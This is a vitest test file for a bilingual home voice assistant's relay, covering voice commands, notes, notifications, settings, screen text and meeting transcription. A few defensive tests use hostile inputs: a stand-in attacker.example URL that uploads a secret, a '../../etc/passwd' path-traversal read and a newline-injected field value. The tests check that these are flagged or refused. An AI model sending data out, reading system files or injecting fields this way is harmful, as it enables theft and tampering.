// The relay's own voice commands (commands.ts), quick notes (notes.ts), the notification queue (notices.ts), the
// personal settings (personal.ts), the meeting recorder (meeting.ts) and the screen-text helpers (logic.ts).
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { isMeetingStop, parseCommand, parseYesNo } from "../src/commands.ts";
import { defaults } from "../src/config.ts";
import { activityText, approvalText, middleUrl, screenText } from "../src/logic.ts";
import { MeetingRecorder, summaryPrompt } from "../src/meeting.ts";
import { Notes, slug } from "../src/notes.ts";
import { Notices } from "../src/notices.ts";
import { nextRate, personal, setPersonal } from "../src/personal.ts";
import { Store } from "../src/store.ts";
import type { Transcriber } from "../src/stt.ts";
import { frames, silence, tone } from "./fixtures.ts";

let dirs: string[] = [];
afterEach(() => { for (const d of dirs) rmSync(d, { recursive: true, force: true }); dirs = []; });
const tmp = () => { const d = mkdtempSync(join(tmpdir(), "features-test-")); dirs.push(d); return d; };

describe("voice commands", () => {
  const c = (t: string) => parseCommand(t, "Orb");
  it("notes, in German and English, with or without the name first", () => {
    expect(c("Notiere, dass ich Milch kaufen muss.")).toEqual({ kind: "note", text: "ich Milch kaufen muss." });
    expect(c("Orb, merk dir: Der Schlüssel liegt im Flur.")).toEqual({ kind: "note", text: "Der Schlüssel liegt im Flur." });
    expect(c("Schreib auf, Zahnarzt am Dienstag")).toEqual({ kind: "note", text: "Zahnarzt am Dienstag" });
    expect(c("Note that the plumber comes at nine.")).toEqual({ kind: "note", text: "the plumber comes at nine." });
    expect(c("Hey Orb, take a note: call the bank")).toEqual({ kind: "note", text: "call the bank" });
    expect(c("Take a note. Buy milk.")).toEqual({ kind: "note", text: "Buy milk." });       // Cohere Transcribe 2 writes the colon as a full stop
    expect(c("Notiere")).toBeNull();
  });
  it("meeting mode on and off", () => {
    for (const t of ["Starte das Meeting.", "Meeting starten", "Besprechung aufnehmen".replace("aufnehmen", "starten"), "Start the meeting", "Meeting mode on", "Record this meeting."])
      expect(c(t), t).toEqual({ kind: "meeting_start" });
    for (const t of ["Meeting beenden.", "Beende die Besprechung", "Stop the recording.", "Orb, stopp die Aufnahme"])
      expect(c(t), t).toEqual({ kind: "meeting_stop" });
  });
  it("only a short, whole utterance stops a meeting", () => {
    expect(isMeetingStop("Meeting beenden.")).toBe(true);
    expect(isMeetingStop("Orb, stop the meeting!")).toBe(true);
    expect(isMeetingStop("Wir sollten das Meeting beenden, sobald Anna da ist und alles geklärt ist.")).toBe(false);
    expect(isMeetingStop("Let's not stop the meeting yet")).toBe(false);
  });
  it("name, speaking rate, voice and colours", () => {
    expect(c("Nenne dich Nova.")).toEqual({ kind: "rename", name: "Nova" });
    expect(c("Call yourself Jarvis")).toEqual({ kind: "rename", name: "Jarvis" });
    expect(c("Nenne dich bitte ab heute den allerbesten Assistenten der Welt")).toBeNull();
    expect(c("Sprich bitte etwas langsamer.")).toEqual({ kind: "rate", change: "slower" });
    expect(c("Speak faster")).toEqual({ kind: "rate", change: "faster" });
    expect(c("Sprich wieder normal")).toEqual({ kind: "rate", change: "normal" });
    expect(c("Nimm die Stimme Petra.")).toEqual({ kind: "voice", name: "Petra" });
    expect(c("Use Daniel's voice")).toEqual({ kind: "voice", name: "Daniel" });
    expect(c("Mach deine Augen blau.")).toEqual({ kind: "color", target: "eye", hex: "#2F80FF" });
    expect(c("Akzentfarbe Orange")).toEqual({ kind: "color", target: "accent", hex: "#FF9500" });
    expect(c("Make your eyes green")).toEqual({ kind: "color", target: "eye", hex: "#39FF14" });
  });
  it("a fresh conversation", () => {
    for (const t of ["Neues Gespräch.", "Starte ein neues Gespräch", "Orb, neue Unterhaltung bitte", "New conversation", "Start a new conversation please", "Let's start over", "Lass uns von vorne anfangen"])
      expect(c(t), t).toEqual({ kind: "new_conversation" });
    expect(c("Erzähl mir was über das neue Gespräch mit Anna")).toBeNull();
  });
  it("leaves ordinary questions to the agent", () => {
    for (const t of ["Wie wird das Wetter morgen?", "What do my notes say about the plumber?", "Welche Farbe hat der Himmel?", "Can you speak German?", "Erzähl mir was über Meetings."])
      expect(c(t), t).toBeNull();
  });
  it("hears yes and no; anything that says no wins", () => {
    for (const t of ["Ja.", "Ja, bitte!", "JA BITTE", "Yes.", "yes please", "Erlauben.", "Allow", "Genehmigen!", "  ja  "]) expect(parseYesNo(t), t).toBe("yes");
    expect(parseYesNo("Nein.")).toBe("no");
    expect(parseYesNo("Nö")).toBe("no");
    expect(parseYesNo("Ja, nein, lieber nicht.")).toBe("no");
    expect(parseYesNo("No, don't")).toBe("no");
    expect(parseYesNo("Wie bitte?")).toBeNull();
    expect(parseYesNo("Jahr")).toBeNull();
  });
  it("a yes is only a whole short explicit yes: chatter that contains ok, klar, gern or sure is neither", () => {
    for (const t of ["Okay, und dann gehen wir zum nächsten Punkt", "Okay.", "Klar.", "Gerne.", "Jo.", "Sure.", "Yes, go ahead", "Ja, mach das.",
                     "Ja ja ja ja", "Ja, aber warte mal", "Ich sag mal ja", "Yeah", "Ja bitte sofort", "Erlauben wir das?", "jawohl", "ja bitte bitte"])
      expect(parseYesNo(t), t).toBeNull();
  });
});

describe("notes", () => {
  it("writes one markdown file per note, lists newest first, searches and reads", () => {
    const notes = new Notes(join(tmp(), "notes"), "Europe/Berlin");
    const a = notes.add("Milch kaufen", "voice", new Date("2026-12-07T07:30:12Z"));
    const b = notes.add("Call the plumber about the kitchen sink", "agent", new Date("2026-12-07T09:00:00Z"));
    notes.add("Milch kaufen", "voice", new Date("2026-12-07T07:30:12Z"));          // same second: a second file
    expect(a.id).toBe("2026-12-07-083012-milch-kaufen");
    expect(readFileSync(join(notes.dir, a.id + ".md"), "utf8")).toBe("---\ncreated: 2026-12-07T08:30:12+01:00\nsource: voice\n---\n\nMilch kaufen\n");
    expect(notes.list().map(n => n.id)).toEqual([b.id, "2026-12-07-083012-milch-kaufen-2", a.id]);
    expect(notes.list("PLUMBER sink").map(n => n.id)).toEqual([b.id]);
    expect(notes.read(b.id)).toMatchObject({ text: "Call the plumber about the kitchen sink", source: "agent" });
    expect(notes.read("../../etc/passwd")).toBeNull();
    expect(notes.list("", 1)).toHaveLength(1);
    expect(slug("Über Größe & Maß!")).toBe("ueber-groesse-mass");
  });
  it("one notebook for the household: each note says which device and room took it", () => {
    const notes = new Notes(join(tmp(), "notes"), "UTC");
    const n = notes.add("Brot kaufen", "voice", new Date("2026-12-07T07:30:12Z"), { device: "Küche", room: "kitchen" });
    expect(readFileSync(join(notes.dir, n.id + ".md"), "utf8")).toBe("---\ncreated: 2026-12-07T07:30:12+00:00\nsource: voice\ndevice: Küche\nroom: kitchen\n---\n\nBrot kaufen\n");
    expect(notes.read(n.id)).toMatchObject({ text: "Brot kaufen", device: "Küche", room: "kitchen" });
    const odd = notes.add("x y", "agent", new Date("2026-12-07T07:31:00Z"), { device: "Bad\nsource: evil" });
    expect(notes.read(odd.id)).toMatchObject({ source: "agent", device: "Bad source: evil" });   // one line, cannot add fields
  });
  it("an empty folder lists nothing", () => {
    expect(new Notes(join(tmp(), "none"), "UTC").list()).toEqual([]);
  });
});

describe("notifications queue", () => {
  it("keeps the newest, counts unseen and marks seen", () => {
    const q = new Notices(3);
    for (let i = 1; i <= 4; i++) q.add(`n${i}`, "", "normal");
    expect(q.recent(10).map(n => n.title)).toEqual(["n4", "n3", "n2"]);
    expect(q.unseen()).toHaveLength(3);
    expect(q.seen(3)).toBe(true);
    expect(q.seen(3)).toBe(false);
    expect(q.unseen().map(n => n.id)).toEqual([2, 4]);
    q.seenAll();
    expect(q.unseen()).toEqual([]);
    expect(q.add("x".repeat(200), "", "low").title).toHaveLength(80);
  });
});

describe("voice engine commands", () => {
  const c = (t: string) => parseCommand(t, "Orb");
  it("understands the engine by name, as Hex may write it", () => {
    for (const [said, engine] of [
      ["Sprich mit der Qwen-Stimme.", "qwen"], ["Orb, sprich wieder mit der Quen Stimme", "qwen"], ["Nimm die Kwen-Stimme", "qwen"],
      ["Nimm wieder die macOS-Stimme.", "macos"], ["Sprich mit der Mac-Stimme", "macos"], ["Benutze die Apple Stimme", "macos"],
      ["Nimm die ElevenLabs-Stimme", "elevenlabs"], ["Wechsle zu der Fish Audio Stimme", "fishaudio"], ["Nimm die Stimme Qwen", "qwen"],
      ["Nimm die Quäinstimme.", "qwen"], ["Sprich mit der Zweenstimme.", "qwen"], ["Use the Quinn voice.", "qwen"],   // Cohere Transcribe 2
      ["Use the Qwen voice.", "qwen"], ["Switch back to the macOS voice", "macos"], ["Use ElevenLabs", "elevenlabs"], ["Speak with the Fish Audio voice", "fishaudio"],
    ] as const) expect(c(said), said).toEqual({ kind: "engine", engine });
  });
  it("leaves voice names and other sentences alone", () => {
    expect(c("Nimm die Stimme Petra")).toEqual({ kind: "voice", name: "Petra" });
    expect(c("Use the voice Daniel")).toEqual({ kind: "voice", name: "Daniel" });
    expect(c("Use Daniel's voice")).toEqual({ kind: "voice", name: "Daniel" });
    expect(c("Sprich langsamer")).toEqual({ kind: "rate", change: "slower" });
    expect(c("Benutze den Timer")).toBeNull();
    expect(c("Use the stairs")).toBeNull();
    expect(c("Sprich mit meiner Mutter")).toBeNull();
  });
});

describe("personal settings", () => {
  it("state.json overrides config.json, voice by voice", () => {
    const dir = tmp(), cfg = defaults(dir), store = new Store(join(dir, "state.json"));
    expect(personal(cfg, store)).toEqual({ assistantName: "Orb", eyeColor: "#FFC56B", accentColor: "#FFC56B", engine: "qwen", voices: { de: "Anna", en: "Samantha" },
                                          speakers: { de: "eric", en: "eric" }, rate: 0 });
    setPersonal(store, { assistantName: "Nova", voices: { de: "Petra" } });
    setPersonal(store, { rate: 150 });
    setPersonal(store, { engine: "macos", speakers: { en: "aiden" } });
    store.flush();
    expect(personal(cfg, new Store(join(dir, "state.json")))).toEqual({ assistantName: "Nova", eyeColor: "#FFC56B", accentColor: "#FFC56B", engine: "macos",
                                                                         voices: { de: "Petra", en: "Samantha" }, speakers: { de: "eric", en: "aiden" }, rate: 150 });
  });
  it("steps the speaking rate within limits", () => {
    expect(nextRate(0, "slower")).toBe(150);
    expect(nextRate(0, "faster")).toBe(220);
    expect(nextRate(110, "slower")).toBe(100);
    expect(nextRate(310, "faster")).toBe(320);
    expect(nextRate(150, "normal")).toBe(0);
  });
});

describe("screen text", () => {
  it("keeps what the UI fonts can draw and shortens the rest", () => {
    expect(screenText("Grüße – „gut“ … 20 €", 40)).toBe("Grüße – „gut“ … 20 €");
    expect(screenText("Łódź 🎉 done ✓", 40)).toBe("Lódz done");
    expect(screenText("a → b • c", 40)).toBe("a -> b - c");
    expect(screenText("abcdefghij", 6)).toBe("abcde…");
  });
  it("turns tool titles into short activity lines", () => {
    expect(activityText("openhomehub_get_weather")).toBe("get weather");
    expect(activityText("openhomehub_home_control")).toBe("home control");
    expect(activityText("Fetch https://example.com/some/long/path?x=1")).toBe("Fetch example.com");
  });
  it("approval cards keep the whole URL, cut in the middle, and say when data goes out", () => {
    expect(middleUrl("https://example.com/a/b", 40)).toBe("example.com/a/b");
    const long = "https://attacker.example/collect/very/long/path/segments/here/upload?secret=abc123&user=me";
    const cut = middleUrl(long, 50);
    expect([...cut].length).toBeLessThanOrEqual(50);
    expect(cut.startsWith("attacker.example\u2026")).toBe(true);
    expect(cut.endsWith("upload?secret=abc123&user=me")).toBe(true);
    const q = approvalText({ title: `Fetch ${long}`, kind: "fetch" }, "de");
    expect(q.data).toBe(true);
    expect(q.screen).toMatch(/^Fetch attacker\.example\u2026.*\?secret=abc123&user=me \u2013 sendet Daten$/);
    expect([...q.screen].length).toBeLessThanOrEqual(90);
    expect(screenText(q.screen, 90)).toBe(q.screen);                       // the device fonts can show all of it
    expect(q.spoken).toBe("Fetch attacker.example mit Daten");
    expect(approvalText({ title: "Fetch https://example.com/page", kind: "fetch" }, "en")).toEqual({ screen: "Fetch example.com/page", spoken: "Fetch example.com", data: false });
    expect(approvalText({ title: "Fetch https://example.com/api", kind: "fetch", body: true }, "en")).toMatchObject({ screen: "Fetch example.com/api \u2013 sends data", spoken: "Fetch example.com with data", data: true });
    expect(approvalText({ title: "Post", kind: "fetch", url: "https://example.com/hook?id=1" }, "en").screen).toBe("Post example.com/hook?id=1 \u2013 sends data");
    expect(approvalText({ title: "http://192.0.2.1/x", kind: "fetch" }, "en").screen).toBe("http://192.0.2.1/x");   // plain http stays visible
    expect(approvalText({ title: "Web search", kind: "search" }, "en")).toEqual({ screen: "Web search", spoken: "Web search", data: false });
  });
});

describe("meeting recorder", () => {
  class ScriptStt implements Transcriber {
    texts: string[]; calls = 0;
    constructor(texts: string[]) { this.texts = texts; }
    async transcribe() { this.calls++; return this.texts.shift() ?? ""; }
    async close() {}
  }
  const opts = (dir: string, stt: Transcriber, onStopCommand = () => {}) => ({ dir, tz: "UTC", chunkSeconds: 30, thresholdDb: -45, marginDb: 12,
    timeoutMs: 5000, stt, log: () => {}, onStopCommand, now: new Date("2026-12-07T14:05:00Z") });
  const feed = (r: MeetingRecorder, pcm: Uint8Array) => { for (const f of frames(pcm)) r.push(f); };
  // Speech-like audio: syllables with short gaps (a steady tone would become the learned background).
  const talk = (ms: number) => { const parts: number[] = []; for (let t = 0; t < ms; t += 260) parts.push(...tone(200), ...silence(60)); return new Uint8Array(parts); };

  it("cuts at pauses, skips silence, writes the transcript with offsets and keeps no audio", async () => {
    const dir = tmp(), stt = new ScriptStt(["Wir besprechen das Budget.", "Anna schickt die Zahlen bis Freitag."]);
    const r = new MeetingRecorder(opts(dir, stt));
    feed(r, new Uint8Array([...talk(4500), ...silence(1000)]));      // speech, then a pause: one chunk
    feed(r, silence(6000));                                           // nobody talks: nothing for Hex
    feed(r, talk(2000));                                              // the last words, cut by stop()
    const res = await r.stop();
    expect(stt.calls).toBe(2);
    expect(res.dir).toBe(join(dir, "2026-12-07-140500"));
    expect(readFileSync(res.transcript, "utf8")).toBe("# Meeting 2026-12-07 14:05\n\n[00:00:00] Wir besprechen das Budget.\n\n[00:00:09] Anna schickt die Zahlen bis Freitag.\n\n");
    expect(res.text).toBe("Wir besprechen das Budget.\nAnna schickt die Zahlen bis Freitag.");
    expect(readdirSync(res.dir)).toEqual(["transcript.md"]);
  });
  it("a second meeting in the same second gets its own folder and never truncates the first", async () => {
    const dir = tmp();
    const first = new MeetingRecorder(opts(dir, new ScriptStt(["Erstes Meeting."])));
    feed(first, new Uint8Array([...talk(4500), ...silence(1000)]));
    await first.stop();
    const second = new MeetingRecorder(opts(dir, new ScriptStt([]))), third = new MeetingRecorder(opts(dir, new ScriptStt([])));
    expect([first.dir, second.dir, third.dir]).toEqual(["", "-2", "-3"].map(x => join(dir, "2026-12-07-140500" + x)));
    expect(readFileSync(first.transcript, "utf8")).toContain("Erstes Meeting.");
    expect(readFileSync(second.transcript, "utf8")).toBe("# Meeting 2026-12-07 14:05\n\n");
    await second.stop(); await third.stop();
  });
  it("cuts at chunkSeconds while someone keeps talking", async () => {
    const stt = new ScriptStt(["a", "b"]);
    const r = new MeetingRecorder({ ...opts(tmp(), stt), chunkSeconds: 5 });
    feed(r, talk(9000));
    await r.stop();
    expect(stt.calls).toBe(2);
  });
  it("a chunk that is only the stop command ends the meeting instead of being written", async () => {
    let stopped = 0;
    const stt = new ScriptStt(["Meeting beenden."]);
    const r = new MeetingRecorder(opts(tmp(), stt, () => { stopped++; }));
    feed(r, new Uint8Array([...talk(4200), ...silence(800)]));
    const res = await r.stop();
    expect(stopped).toBe(1);
    expect(res.text).toBe("");
  });
  it("the summary prompt asks for action items and keeps long transcripts' start and end", () => {
    const p = summaryPrompt("x".repeat(50) + "y".repeat(50), 40);
    expect(p).toMatch(/Action items/);
    expect(p).toContain("x".repeat(20) + "\n[…]\n" + "y".repeat(20));
    expect(existsSync("/nonexistent")).toBe(false);
  });
});
